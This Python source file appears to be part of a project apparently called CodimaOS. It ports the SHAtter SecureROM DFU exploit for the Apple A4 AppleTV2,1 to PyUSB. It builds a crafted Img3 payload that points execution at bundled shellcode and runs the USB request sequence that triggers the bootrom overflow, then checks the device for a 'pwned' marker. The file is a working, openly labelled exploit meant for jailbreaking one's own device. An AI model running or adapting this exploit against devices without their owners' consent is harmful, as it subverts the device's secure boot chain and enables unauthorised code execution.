"""SHAtter (segment overflow) for S5L8930 secure ROM DFU.

Ported from ipwndfu's SHAtter.py (posixninja, pod2g, axi0mX) to Python 3 +
PyUSB. The payload layout is byte-identical to the original.
SPDX-License-Identifier: GPL-3.0-or-later
"""

from __future__ import annotations

import re
import struct
import time
from pathlib import Path

import usb.core

from . import dfu
from .util import CodimaError, log, package_data

SHELLCODE_ADDRESS = 0x8402F198
SUPPORTED_CPID = "CPID:8930"
SUPPORTED_BDID = "BDID:10"
REQUIRED_SRTG = "SRTG:[iBoot-574.4]"
PWNED_MARKER = "PWND:[SHAtter]"


def _shellcode_path() -> Path:
    path = package_data("SHAtter-shellcode.bin")
    if not path.exists():
        raise CodimaError(
            f"SHAtter shellcode missing at {path}; the installation is "
            "incomplete."
        )
    return path


def generate_payload() -> bytes:
    shellcode_address = SHELLCODE_ADDRESS + 1
    data = struct.pack("<40sI", b"\xF0" * 40, shellcode_address)
    tags = data + struct.pack(
        "<4s2I4s2I",
        b"SHSH"[::-1],
        12,
        0,
        b"CERT"[::-1],
        12,
        0,
    )
    header = struct.pack(
        "<4s3I4s",
        b"Img3"[::-1],
        20 + len(tags),
        len(tags),
        len(data),
        b"ibss"[::-1],
    )
    shellcode = _shellcode_path().read_bytes()
    if len(shellcode) > 1024:
        raise CodimaError("SHAtter shellcode is larger than expected")
    return header + tags + shellcode


def _acquire(serial_match: str | None = None, timeout: float = 8.0):
    """Acquire a DFU interface, optionally selecting a specific Apple ECID."""
    deadline = time.time() + timeout
    while True:
        devices = usb.core.find(
            find_all=True,
            idVendor=dfu.APPLE_VID,
            idProduct=dfu.DFU_PID,
        )
        for dev in devices or ():
            try:
                serial = dfu.serial_of(dev)
            except usb.core.USBError:
                dfu.release(dev)
                continue
            if serial_match is None or serial_match in serial.split():
                return dev
            dfu.release(dev)
        if time.time() >= deadline:
            raise CodimaError(
                "The original Apple TV DFU device disappeared during the exploit. "
                "Re-enter DFU mode and try again."
            )
        time.sleep(0.05)


def _ecid_match(serial: str) -> str:
    """Return the stable ECID token used to reacquire this exact Apple device."""
    match = re.search(r"\bECID:([0-9a-fA-F]+)\b", serial, re.IGNORECASE)
    if match is None:
        raise CodimaError(
            "The Apple DFU serial descriptor did not expose an ECID; "
            "refusing to continue across USB re-enumeration without a stable device identity."
        )
    return match.group(0)


def _run_on_dfu(action, serial_match: str):
    """Run one DFU operation on the same Apple device and release its USB handle."""
    dev = _acquire(serial_match=serial_match)
    try:
        return action(dev)
    finally:
        dfu.release(dev)


def is_pwned(serial: str) -> bool:
    """Return true only for the SHAtter marker used by this exact payload."""
    return PWNED_MARKER in serial.split()


def has_foreign_pwned_marker(serial: str) -> bool:
    """Detect a pwned state created by an exploit other than this SHAtter path."""
    return any(token.startswith("PWND:[") for token in serial.split()) and not is_pwned(serial)


def _has_serial_field(serial: str, field: str) -> bool:
    return field in serial.split()


def check_device(serial: str) -> None:
    if not _has_serial_field(serial, SUPPORTED_CPID):
        raise CodimaError(
            "CodimaOS requires the S5L8930 Apple A4. "
            f"Device serial: {serial}"
        )
    if not _has_serial_field(serial, SUPPORTED_BDID):
        raise CodimaError(
            "This is not an AppleTV2,1 board (expected BDID 0x10). "
            f"Device serial: {serial}"
        )
    if not _has_serial_field(serial, REQUIRED_SRTG):
        raise CodimaError(
            "Device is not in SecureROM DFU mode (expected "
            f"{REQUIRED_SRTG}). Serial: {serial}"
        )


def acquire_target(timeout: float = 60.0):
    """Find the AppleTV2,1 DFU device among all attached Apple DFU devices."""
    deadline = time.time() + timeout
    while True:
        devices = usb.core.find(
            find_all=True,
            idVendor=dfu.APPLE_VID,
            idProduct=dfu.DFU_PID,
        )
        for dev in devices or ():
            try:
                serial = dfu.serial_of(dev)
                check_device(serial)
                _ecid_match(serial)
            except (CodimaError, usb.core.USBError):
                dfu.release(dev)
                continue
            try:
                dev.set_configuration()
            except usb.core.USBError:
                pass
            return dev, serial
        if time.time() >= deadline:
            raise CodimaError(
                "No supported AppleTV2,1 DFU device was found. "
                "Expected CPID:8930, BDID:10 and SRTG:[iBoot-574.4]. "
                "Other Apple devices may be connected, but they will not be selected."
            )
        time.sleep(0.05)


def exploit(timeout: float = 5.0) -> bool:
    """Run SHAtter, returning True when it newly pwns the device.

    Returns False only when the exact supported device is already SHAtter-pwned.
    A marker from another exploit is never accepted as a SHAtter result.
    """
    dev, serial = acquire_target(timeout=timeout)
    try:
        log(f"found supported AppleTV2,1 target: {serial}")

        # Validate the hardware before honoring any PWND marker. Other DFU
        # exploits (for example limera1n/checkm8) must not authorize an
        # AppleTV2,1-specific openiBoot image upload.
        check_device(serial)
        serial_match = _ecid_match(serial)
        if is_pwned(serial):
            log("device is already in SHAtter-pwned DFU mode")
            return False
        if has_foreign_pwned_marker(serial):
            raise CodimaError(
                "The Apple TV is already pwned by a different exploit. "
                "Re-enter SecureROM DFU mode before running CodimaOS SHAtter."
            )

        log("running SHAtter (this takes a few seconds)")
        dfu.reset_counters(dev)
        dfu.get_data(dev, 0x40)
        dfu.usb_reset(dev)
    finally:
        dfu.release(dev)

    _run_on_dfu(dfu.request_image_validation, serial_match)
    _run_on_dfu(lambda device: dfu.get_data(device, 0x2C000), serial_match)

    time.sleep(0.5)

    def prime_second_stage(device):
        dfu.reset_counters(device)
        dfu.get_data(device, 0x140)
        dfu.usb_reset(device)

    _run_on_dfu(prime_second_stage, serial_match)
    _run_on_dfu(dfu.request_image_validation, serial_match)

    def send_payload(device):
        dfu.send_data(device, generate_payload())
        dfu.get_data(device, 0x2C000)

    _run_on_dfu(send_payload, serial_match)
    time.sleep(0.5)

    serial = _run_on_dfu(dfu.serial_of, serial_match)
    if not is_pwned(serial):
        raise CodimaError(
            "SHAtter did not take. Re-enter DFU mode and retry; if it keeps "
            "failing, use a different USB port/cable."
        )

    log(f"device is now in SHAtter-pwned DFU mode ({serial})")
    return True
